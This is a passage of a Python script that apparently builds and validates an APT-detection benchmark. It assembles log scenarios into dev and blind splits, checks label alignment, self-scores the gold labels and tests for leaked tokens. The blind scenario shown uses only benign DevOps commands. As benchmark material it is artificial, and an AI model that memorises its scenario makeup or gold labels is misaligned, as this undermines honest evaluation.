    for fname, items in zstreams.items():
        if fname in ("conn.json", "dns.json"):
            for it in items:
                if str(it.get("id.resp_h") or "") == "10.0.5.13":
                    continue
                w.add(f"data/SENSOR-PANDA-BG/{fname}", json.dumps(it, ensure_ascii=False, separators=(",", ":")))
    w.add_bulk(
        "data/OPS-DESK-01.panda.local/ecar.json",
        pool.oilrig_clean_slice(125000, 25000, host_name="OPS-DESK-01.panda.local", target_base_ts=base_ts),
    )
    return w.finalize()


def build_blind_07_benign_dev_soc(pool: CleanPoolCache) -> dict[str, Any]:
    w = ScenarioWriter(
        BENCH_BLIND_DIR / "blind-07-benign-dev-soc-mixed",
        "blind-07-benign-dev-soc-mixed",
        "blind",
        "PURE BENIGN MULTI-OS: NEWYORK clean Windows + Win-APT clean Windows + CyberClear clean Linux + benign DevOps bash + UWF benign Zeek",
    )
    base_ts = 1725000000.0
    sm_n, sc_n = pool.apt29_clean_host("NEWYORK", limit=14000, target_base_ts=base_ts, host_override="CI-WIN-01.dev.local")
    w.add_bulk("data/CI-WIN-01.dev.local/windows_event_sysmon.xml", sm_n)
    w.add_bulk("data/CI-WIN-01.dev.local/windows_event_security.xml", sc_n)
    sm_w, sc_w = pool.winapt_benign_xml(host_name="QA-WIN-02.dev.local", target_base_ts=base_ts)
    w.add_bulk("data/QA-WIN-02.dev.local/windows_event_sysmon.xml", sm_w)
    w.add_bulk("data/QA-WIN-02.dev.local/windows_event_security.xml", sc_w)
    w.add_bulk(
        "data/CI-WIN-01.dev.local/ecar.json",
        pool.oilrig_clean_slice(50000, 22000, host_name="CI-WIN-01.dev.local", target_base_ts=base_ts),
    )
    syslogs, web_bg = load_cyberclear_linux_bg(base_ts)
    w.add_bulk("data/BUILD-LNX-01.dev.local/syslog.log", syslogs)
    w.add_bulk("data/BUILD-LNX-01.dev.local/web_access.log", web_bg)
    for i, cmd in enumerate(
        (
            "git status && git pull --ff-only origin main",
            "pytest -q tests/unit",
            "docker ps --format '{{.Names}} {{.Status}}'",
            "curl -sSf http://10.42.20.10/healthz",
            "sudo systemctl reload nginx",
            "tar czf /var/backups/release_2025.tar.gz /srv/app/dist",
        )
    ):
        w.add_bash_entry("data/BUILD-LNX-01.dev.local/bash_history/ci.bash_history", base_ts + 120 + i * 70, cmd)
    w.add_bulk("data/SENSOR-DEVOPS/conn.json", pool.zeek_benign_slice("uwf-zeekdata22-0af89d10", 14000, target_base_ts=base_ts))
    return w.finalize()


def count_file_records(path: Path) -> int:
    name = path.name
    if name.endswith(".xml"):
        return len(_XML_EVENT_RE.findall(path.read_text(encoding="utf-8")))
    if name.endswith(".bash_history"):
        return sum(1 for ln in path.read_text(encoding="utf-8").splitlines() if re.fullmatch(r"#\d+", ln.strip()))
    with path.open("r", encoding="utf-8") as f:
        return sum(1 for _ in f)


def validate_scenario(scen_dir: Path) -> dict[str, Any]:
    errors: list[str] = []
    idx_path = scen_dir / "Label_Index.json"
    lbl_path = scen_dir / "Label.json"
    data_dir = scen_dir / "data"

    if not idx_path.is_file() or not lbl_path.is_file() or not data_dir.is_dir():
        return {"scenario": scen_dir.name, "ok": False, "errors": ["Missing Label_Index.json, Label.json, or data/"]}

    idx = json.loads(idx_path.read_text(encoding="utf-8"))
    lbl = json.loads(lbl_path.read_text(encoding="utf-8"))

    actual_files = sorted(
        str(p.relative_to(scen_dir)).replace("\\", "/")
        for p in data_dir.rglob("*")
        if p.is_file()
    )
    for rel in actual_files:
        if not is_official_relpath(rel):
            errors.append(f"Non-official file: {rel}")

    indexed_by_file: dict[str, set[int]] = defaultdict(set)
    for pid, meta in idx.items():
        if not pid.startswith("pr-"):
            errors.append(f"Invalid PID prefix: {pid}")
        fp = meta.get("filepath", "")
        ln = meta.get("linenumber", 0)
        if not is_official_relpath(fp):
            errors.append(f"Non-official indexed filepath: {fp}")
        indexed_by_file[fp].add(ln)

    if set(actual_files) != set(indexed_by_file.keys()):
        errors.append(f"File set mismatch: actual={len(actual_files)} vs indexed={len(indexed_by_file)}")

    for rel in actual_files:
        rec_count = count_file_records(scen_dir / rel)
        lns = indexed_by_file[rel]
        if len(lns) != rec_count or (rec_count > 0 and (min(lns) != 1 or max(lns) != rec_count)):
            errors.append(f"Line alignment mismatch in {rel}: actual={rec_count}, indexed={len(lns)}")

    gold_set = set(lbl["physical_id_set"])
    dangling = gold_set - set(idx.keys())
    if dangling:
        errors.append(f"Dangling gold IDs: {len(dangling)}")

    self_pred = {
        "ta_physical_ids": lbl["ta_physical_ids"],
        "physical_id_set": lbl["physical_id_set"],
    }
    tmp_pred = scen_dir / ".tmp_self_pred.json"
    try:
        tmp_pred.write_text(json.dumps(self_pred, ensure_ascii=False), encoding="utf-8")
        rep = evaluate_files(lbl_path, tmp_pred, ta_evidence_limit=3)
        if rep.get("status") != "ok" or abs(float(rep.get("score", 0.0)) - 100.0) > 1e-6:
            errors.append(f"Self-score failed: status={rep.get('status')} score={rep.get('score')}")
    finally:
        tmp_pred.unlink(missing_ok=True)

    parsed_ids: set[str] = set()
    leak_hits: list[str] = []
    for ev in iter_normalized_events(idx_path, data_dir):
        parsed_ids.add(ev.physical_id)
        if ev.physical_id in gold_set:
            blob = f"{ev.image_path} {ev.command_line} {ev.target_path} {ev.summary}"
            for tok in LEAK_GUARD_TOKENS:
                if tok.lower() in blob.lower():
                    leak_hits.append(f"{ev.physical_id}:{tok}")
    if len(parsed_ids) != len(idx):
        errors.append(f"Parser coverage mismatch: parsed={len(parsed_ids)} vs index={len(idx)}")
    if leak_hits:
        errors.append(f"Leaky benchmark tokens in gold: {leak_hits[:5]}")

    return {
        "scenario": scen_dir.name,
        "ok": not errors,
        "records": len(idx),
        "gold": len(gold_set),
        "steps": len(lbl["storyline_attack_steps"]),
        "tactics": sorted(lbl["ta_physical_ids"].keys()),
        "files": len(actual_files),
        "errors": errors,
    }


def validate_all() -> int:
    all_ok = True
    total_recs = 0
    total_gold = 0
    all_tactics: set[str] = set()
    for root_name, root in (("bench_dev", BENCH_DEV_DIR), ("bench_blind", BENCH_BLIND_DIR)):
        if not root.is_dir():
            print(f"[ERROR] Missing directory: {root}", file=sys.stderr)
            return 2
        print(f"\n=== Validating {root_name} ===")
        for scen in sorted(root.iterdir()):
            if not scen.is_dir():
                continue
            res = validate_scenario(scen)
            total_recs += res.get("records", 0)
            total_gold += res.get("gold", 0)
            all_tactics.update(res.get("tactics", []))
            status = "PASS" if res["ok"] else "FAIL"
            print(
                f"  [{status}] {res['scenario']:<40} | N={res.get('records',0):>6} | "
                f"gold={res.get('gold',0):>3} | steps={res.get('steps',0):>2} | "
                f"files={res.get('files',0):>2} | tas={res.get('tactics',[])}"
            )
            if not res["ok"]:
                all_ok = False
                for err in res["errors"]:
                    print(f"    -> ERROR: {err}", file=sys.stderr)
    print(f"\nTOTAL: records={total_recs}, gold={total_gold}, unique_tactics={len(all_tactics)} {sorted(all_tactics)}")
    return 0 if all_ok else 1


def build_all() -> int:
    pool = CleanPoolCache()
    builders = [
        build_dev_01_apt29,
        build_dev_02_oilrig,
        build_dev_03_msf_comsvcs,
        build_dev_04_empire_dcsync_wmi,
        build_dev_05_impair_vs_stealth,
        build_dev_06_proxylogon,
        build_dev_07_cyberclear_linux_web,
        build_dev_08_cyberclear_linux_ransom,
        build_dev_09_covenant_winrm_wmi,
        build_dev_10_dapt_rubeus_psexec,
        build_dev_11_benign_win_apt,
        build_dev_12_benign_vagrant_edge,
        build_dev_13_benign_it_change,
        build_dev_14_benign_exchange,
        build_blind_01_msf_dumpert,
        build_blind_02_purplesharp_eventlog,
        build_blind_03_cobaltstrike_dcom,
        build_blind_04_linux_exfil_impact,
        build_blind_05_lolbin_stealth,
        build_blind_06_benign_pandalab,
        build_blind_07_benign_dev_soc,
    ]
    manifest_rows: list[dict[str, Any]] = []
    for fn in builders:
        meta = fn(pool)
        manifest_rows.append(meta)
        print(
            f"Built [{meta['split']:<5}] {meta['scenario']:<40} | "
            f"N={meta['total_records']:>6} | gold={meta['gold_records']:>3} | "
            f"steps={meta['steps']:>2} | tas={meta['tactics']}"
        )
    MANIFEST_PATH.write_text(
        json.dumps(
            {
                "version": "authoritative-v2",
                "official_6_source_contract": True,
                "train_overlap": False,
                "scenarios": manifest_rows,
            },
            ensure_ascii=False,
            indent=2,
        )
        + "\n",
        encoding="utf-8",
    )
    return validate_all()


def main() -> int:
    parser = argparse.ArgumentParser(description="Build and validate authoritative AptAgent benchmark suites.")
    parser.add_argument("--validate-only", action="store_true")
    args = parser.parse_args()
    if args.validate_only:
        return validate_all()
    return build_all()


if __name__ == "__main__":
    raise SystemExit(main())
